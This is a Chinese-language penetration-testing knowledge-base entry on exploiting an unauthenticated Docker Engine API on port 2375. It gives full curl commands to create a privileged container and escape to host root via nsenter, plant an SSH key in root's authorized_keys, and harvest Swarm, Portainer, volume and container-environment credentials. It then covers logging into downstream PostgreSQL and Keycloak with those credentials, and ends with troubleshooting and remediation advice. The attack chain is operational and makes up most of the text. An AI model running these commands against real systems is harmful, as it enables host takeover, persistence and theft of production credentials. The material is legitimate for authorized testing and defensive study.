# Docker Engine 2375 未授权 → 宿主 root → Swarm/Portainer 凭据收割 → 下游生产 DB 凭据闭环验证

## 1. 与其他条目的关系（先看，避免重复劳动）

| 条目 | 形态 | 定位 |
|---|---|---|
| kb 521 `docker-engine-api-2375-unauth-privileged-container-hostroot` | 建特权容器 → 宿主 root → 写 authorized_keys | **主干**：同一未授权原语的通用打法，先读它 |
| kb 766 `docker-api-2375-unauth-existing-container-exec-host-config-c` | 复用既有 bind 容器 exec 只读 | **低噪路线**：不建容器、不落 shell，只读配置 |
| 本条 | 建容器 + nsenter → root → 收割 → **实登下游 DB** | **增量**：① 不依赖 bind mount，直接读 Swarm 卷目录 `/var/lib/docker/volumes/<vol>/_data/`；② Portainer 库 bcrypt 哈希；③ 把"凭据完整、可冒充"推进到"已真实登录"（766 明确止步于前者）；④ `nsenter -t 1` 进宿主 PID1 命名空间的取 root 姿势 |
| kb 629 `host-config-dir-mtls-client-cert-...` | 宿主配置目录 JKS/PFX 私钥 | 拿到宿主读权后的下一层（证书） |

## 2. 前置条件

1. 能从某个落脚点（已控 Web/命令执行主机、跳板）路由到 `<DOCKER>:2375`；本例经内网 Squid `-x http://<PIVOT>:3128`。
2. daemon 为**裸 2375**（无 TLS、无客户端证书、无 authz 插件）。
3. 目标通常是 Swarm 节点，**优先打 Leader/Master**：一次拿到的 `/var/lib/docker/volumes/` 与 service 配置是全集群视角。
4. 目标宿主常无外网出口 → 必须复用 `/images/json` 里**已存在**的镜像。

## 3. 判活

```bash
curl -sS -m 8 -x http://<PIVOT>:3128 http://<DOCKER>:2375/version
# 200 {"Version":"29.7.2","ApiVersion":"1.55","KernelVersion":"5.10.0-46-amd64"}
```

判据：不带任何 `Authorization` 就返回 `Version`/`ApiVersion`。
- 返回 401/403 → authz 插件已开，不是本漏洞。
- TLS/证书错误 → 是 2376，需客户端证书，放弃。
- `client version too new` → 后续路径加版本前缀 `/v1.55`。

顺手看一眼集群视角（只读）：

```bash
curl -sS -x http://<PIVOT>:3128 http://<DOCKER>:2375/info | head -c 800   # Swarm 状态、容器数、root dir
curl -sS -x http://<PIVOT>:3128 "http://<DOCKER>:2375/containers/json?all=1" | head -c 500
curl -sS -x http://<PIVOT>:3128 http://<DOCKER>:2375/images/json \
 | python3 -c 'import sys,json;[print(i["Id"][:25], i.get("RepoTags")) for i in json.load(sys.stdin)]'
```

## 4. 建特权容器（常驻形态，便于多轮 exec）

```bash
# Cmd 用 sleep 让容器常驻；镜像取第 3 步列出的本地已有镜像
curl -sS -x http://<PIVOT>:3128 -X POST \
  "http://<DOCKER>:2375/containers/create?name=<UNIQ>" \
  -H 'Content-Type: application/json' -d '{
    "Image":"sha256:<LOCAL_IMAGE_ID>",
    "Cmd":["/bin/sh","-c","sleep 100000"],
    "HostConfig":{
      "Privileged":true,
      "PidMode":"host",
      "NetworkMode":"host",
      "Binds":["/:/host:rw"]
    }
  }'
# 201 {"Id":"0ca46fc38d97...","Warnings":[]}

curl -sS -x http://<PIVOT>:3128 -X POST "http://<DOCKER>:2375/containers/<UNIQ>/start"
# 204 无 body 即成功
```

要点：`Binds ["/:/host:rw"]` 让宿主根挂到 `/host`（`nsenter` 路线其实不必依赖它，但留着做文件直读更省事）；`Privileged` 是 `nsenter -t 1` 的前提。

## 5. 逃逸取宿主 root（nsenter 进 PID1 命名空间）

```bash
EXEC=$(curl -sS -x http://<PIVOT>:3128 -X POST \
  "http://<DOCKER>:2375/containers/<UNIQ>/exec" -H 'Content-Type: application/json' -d '{
    "AttachStdout":true,"AttachStderr":true,"Tty":false,
    "Cmd":["nsenter","-t","1","-m","-u","-i","-n","-p","--","/bin/sh","-c","id; hostname"]
  }' | python3 -c 'import sys,json;print(json.load(sys.stdin)["Id"])')

curl -sS -x http://<PIVOT>:3128 -X POST \
  "http://<DOCKER>:2375/exec/$EXEC/start" \
  -H 'Content-Type: application/json' -d '{"Detach":false,"Tty":false}' -o resp.bin
```

`Tty:false` 的输出是 8 字节帧头的多路复用流，必须解帧：

```python
b = open('resp.bin','rb').read(); out=[]; i=0
while i+8 <= len(b):
    n = int.from_bytes(b[i+4:i+8],'big'); out.append(b[i+8:i+8+n]); i += 8+n
print((b''.join(out) if out else b).decode('utf-8','replace'))
```

**判据**：`uid=0(root) gid=0(root)` 且 `hostname` 是宿主主机名（如 `DockerMaster`），不是容器随机名。
此时 `/host/etc/shadow`、`/host/etc/docker/**`、`/host/root/.ssh` 全部可读。

> 也可以不用 nsenter，直接把命令写进 create 的 `Cmd`（`/bin/sh -c "id; hostname; cat /host/etc/hostname"`），create→start→`/logs?stdout=1&stderr=1` 三步取回显，少一次 exec。

## 6. 落持久 SSH 入口

```sh
# 在宿主命名空间里执行（nsenter 或 /host 路径均可）
mkdir -p /root/.ssh
echo 'ssh-ed25519 AAAA...<自己的公钥> ops@kali' >> /root/.ssh/authorized_keys
chmod 700 /root/.ssh && chmod 600 /root/.ssh/authorized_keys
ls -l /root/.ssh/authorized_keys     # 期望 -rw------- root root
```

```bash
ssh -o ProxyCommand='python3 px.py %h %p' -i <KEY> -p <SSHD_PORT> root@<DOCKER> 'id; hostname'
# uid=0(root) gid=0(root) / <宿主主机名>
```

要点：用 `>>` 追加，**不要覆盖**原有运维公钥（否则触发告警/断运维）；StrictModes 要求 700/600；非标 sshd 端口（本例 56320）要显式 `-p`。

## 7. 宿主侧凭据收割（本条增量之一）

以 Swarm Leader 为例，按性价比排序：

```bash
# 7.1 Swarm 控制面
docker node ls
docker service ls
docker service inspect <svc>                # 看 Env：KEYCLOAK_ADMIN / *_PASSWORD / DB 连接串

# 7.2 卷目录直读（不依赖 bind mount，Portainer 卷 / 应用数据卷都在这里）
ls /var/lib/docker/volumes/
cat /var/lib/docker/volumes/<APP>_data/_data/default.json
# 典型内容：PG_USER=... PG_PASSWORD=... PG_DATABASE=... PG_HOST=<PG_IP>；上游机构 xxx_PASS=...

grep -rEil 'password|passwd|secret|token|clientid|bearer' \
  /var/lib/docker/volumes/*/_data/ 2>/dev/null | head -50

# 7.3 Portainer 管理哈希
sqlite3 /var/lib/docker/volumes/portainer_data/_data/portainer.db \
  "select id,username,role,password from users;"
# bcrypt 串可直接拿去做离线比对/复用尝试，不必先破

# 7.4 容器 Env（Keycloak 之类常把 DB 口令放环境变量）
curl -sS -x http://<PIVOT>:3128 "http://<DOCKER>:2375/containers/<cname>/json" \
 | python3 -c 'import sys,json;print("\n".join(json.load(sys.stdin)["Config"]["Env"]))'
```

## 8. 用采集到的凭据实登下游（本条核心增量）

### 8.1 PostgreSQL —— 纯 Python SCRAM-SHA-256（无 psql、无第三方驱动也能登）

有客户端时最省事：

```bash
PGPASSWORD='<PW>' psql -h <PG_IP> -p 5432 -U <USER> -d <DB> -c 'select current_user, current_database();'
```

没有 psql 时自写协议（本例做法），**不需要破解哈希，明文口令直接走 SASL 认证**：

1. `StartupMessage`：`int32 长度 + int32 196608 + "user\0<u>\0database\0<d>\0\0"`。
2. 服务端回 `R` 消息 code 10 + 机制 `SCRAM-SHA-256`。
3. 发 `p`（SASLInitialResponse）：机制名 + `len("n,,n=,r=<client_nonce>")` + `n,,n=,r=<client_nonce>`。
4. 服务端 `R` code 11：`r=<client_nonce+snonce>,s=<salt_b64>,i=<iter>`。
5. 计算：
   - `salted = PBKDF2-HMAC-SHA256(password, salt, iter)`
   - `clientKey = HMAC-SHA256(salted, "Client Key")`；`storedKey = SHA256(clientKey)`
   - `authMessage = client-first-bare + "," + server-first + "," + client-final-without-proof`
   - `clientSignature = HMAC-SHA256(storedKey, authMessage)`；`proof = clientKey XOR clientSignature`
6. `p` 发 `c=biws,r=<full nonce>,p=<b64(proof)>`；服务端 `R` code 12 带 `v=` 校验通过。
7. 之后用 `Q` 消息发简单查询，按 `T`(RowDescription)/`D`(DataRow)/`C`(CommandComplete) 解析，`D` 里按 4 字节长度 + 文本取字段。

**判据**：`select current_user, current_database()` 返回真实账号与库名（本例 `srvkeycloak|keycloak`），而不是 `password authentication failed`。

### 8.2 Keycloak —— 两条路

```bash
# A) 默认口令未改（实测命中）：admin-cli password grant 直接拿管理 token
curl -sS -X POST "http://<KEYCLOAK>/auth/realms/master/protocol/openid-connect/token" \
  -d 'grant_type=password&client_id=admin-cli&username=admin&password=<REDACTED>'
# 拿到 access_token 后：
curl -sS -H "Authorization: Bearer <AT>" "http://<KEYCLOAK>/auth/admin/realms"
curl -sS -H "Authorization: Bearer <AT>" "http://<KEYCLOAK>/auth/admin/realms/<REALM>/clients" \
 | python3 -c 'import sys,json;[print(c["clientId"], c.get("secret")) for c in json.load(sys.stdin)]'

# B) 已从 7.4 拿到 KC_DB_* → 直连 Keycloak 库查表
#   select realm_id, client_id, secret from client;
#   select name, enabled from realm;
```

判据：能列出 realm 列表或从 `client` 表读出非空 `secret`（本例读出 `cliente|CzMI6y9z…`），
这已经不是"配置里有个值"，而是"该值确实归属于该 realm 的该客户端"。

## 9. 失败排查

| 现象 | 原因 | 处理 |
|---|---|---|
| connection refused / timeout | 2375 未监听或落脚点到该网段不通 | 先在落脚点 `nc -vz <DOCKER> 2375`；确认 `-x` 代理能 CONNECT |
| Squid 403 ERR_ACCESS_DENIED | 端口/方法不在白名单 | 试 `http://` 直转而非 CONNECT；换端口白名单内的跳板 |
| TLS/证书错误 | 是 2376 强制 mTLS | **不是本漏洞**，放弃 |
| 400 `client version too new` | 缺 API 版本前缀 | 路径加 `/v1.55` |
| create 409 Conflict | 容器名已存在 | 换 `?name=` |
| create 报 `No such image` | 目标无外网且本地无该镜像 | 用 `/images/json` 里已有的镜像 |
| create 201 但 start 后立刻 exit | `Cmd` 写错/镜像无 `/bin/sh` | 改 `Entrypoint:["/bin/sh"]`，或先 `sleep 100000` 常驻 |
| exec 200 但 body 空 | 容器是 distroless/scratch | 换带 shell 的容器，或 `["cat","<file>"]` |
| 回显乱码 | `Tty:false` 的 8 字节帧头未剥 | 见第 5 节解帧代码，或改 `Tty:true` 取裸文本（跨版本行为不一致） |
| nsenter: operation not permitted | Privileged 被 seccomp/apparmor 限 | `SecurityOpt:["seccomp=unconfined","apparmor=unconfined"]` |
| SSH permission denied | StrictModes / PermitRootLogin / 端口 | 目录 700、文件 600；确认 `-p` 与 `PermitRootLogin yes` |
| PG `password authentication failed` | 口令已轮换，或 pg_hba 只允许 cert/peer/特定来源 | 换 `PG_HOST` 上的应用容器同网段再试；查 pg_hba（需宿主读权） |
| PG 连不上（timeout） | 5432 只对应用网段开放 | 从宿主/同网段容器发起，别从外网直连 |

## 10. 纪律与影响面

- 只创建**自己命名**的容器，不 start/stop/rm/update 任何生产容器与服务。
- `authorized_keys` 用 `>>` 追加；收尾按授权要求清理该公钥。
- 收割阶段只读；本条的"实登"仅限 `select current_user / show tables` 级只读查询，不做写操作。
- 凭据原值不入库、不进报告正文，统一 `<REDACTED>`。

## 11. 修复建议

1. 关闭 `tcp://0.0.0.0:2375`：改 unix socket，或 2376 + TLS 客户端证书 + authz 插件；防火墙全段封禁 2375。
2. 禁止容器 `--privileged`/`PidMode:host`：上 PodSecurity/OPA 或 daemon 侧限制，容器不 bind 宿主 `/`。
3. 生产凭据改由 Vault/KMS 注入，禁止明文落在 `/etc/docker/prod/**`、卷 `_data/*.json`、容器 Env。
4. Swarm `2377/7946/4789` 只允许管理网段；Portainer 与 Keycloak 管理面不暴露到业务网段。
5. Keycloak 首启后立刻改掉 `admin/admin`，`client secret` 轮换；DB 账号按库最小权限拆分。
6. 事件响应：排查宿主 root 的 `authorized_keys` 新增项、`docker events` 里的可疑 create/exec、以及 `client` 表的 secret 使用记录。